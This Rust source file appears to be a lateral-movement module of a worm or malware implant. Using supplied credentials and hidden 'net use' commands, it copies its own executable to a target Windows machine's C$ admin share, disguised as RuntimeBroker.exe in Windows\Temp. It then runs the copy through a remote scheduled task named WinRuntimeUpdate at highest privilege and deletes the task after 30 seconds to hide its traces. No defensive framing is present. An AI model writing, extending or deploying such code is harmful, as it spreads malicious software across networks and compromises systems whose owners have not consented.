use crate::utils::win32;

pub fn smb_copy(local_path: &str, target_host: &str, remote_path: &str) -> bool {
    let unc = format!("\\\\{}\\{}", target_host, remote_path);
    if std::fs::copy(local_path, &unc).is_ok() {
        return true;
    }
    let share = format!("\\\\{}", target_host);
    let _ = win32::run_hidden("net", &["use", &share, "/persistent:no"]);
    let result = std::fs::copy(local_path, &unc).is_ok();
    let _ = win32::run_hidden("net", &["use", &share, "/delete", "/yes"]);
    result
}

#[allow(dead_code)]
pub fn smb_copy_auth(
    local_path: &str,
    target: &str,
    remote_path: &str,
    user: &str,
    pass: &str,
) -> bool {
    let share = format!("\\\\{}\\C$", target);
    let _ = win32::run_hidden(
        "net",
        &[
            "use",
            &share,
            pass,
            &format!("/user:{}", user),
            "/persistent:no",
        ],
    );
    let unc = format!("\\\\{}\\{}", target, remote_path);
    let result = std::fs::copy(local_path, &unc).is_ok();
    let _ = win32::run_hidden("net", &["use", &share, "/delete", "/yes"]);
    result
}

#[allow(dead_code)]
pub fn deploy_and_execute(target: &str, user: &str, pass: &str) -> bool {
    let local_exe = std::env::current_exe().unwrap_or_default();
    let remote_path = "C$\\Windows\\Temp\\RuntimeBroker.exe";
    if !smb_copy_auth(
        &local_exe.to_string_lossy(),
        target,
        remote_path,
        user,
        pass,
    ) {
        return false;
    }
    let task = "WinRuntimeUpdate";
    let exe = "C:\\Windows\\Temp\\RuntimeBroker.exe";
    let _ = win32::run_hidden(
        "schtasks",
        &[
            "/create", "/s", target, "/u", user, "/p", pass, "/tn", task,
            "/tr", exe, "/sc", "once", "/st", "00:00", "/f", "/rl", "highest",
        ],
    );
    let _ = win32::run_hidden(
        "schtasks",
        &["/run", "/s", target, "/u", user, "/p", pass, "/tn", task],
    );
    let t = target.to_string();
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(30));
        let _ = win32::run_hidden("schtasks", &["/delete", "/s", &t, "/tn", task, "/f"]);
    });
    true
}
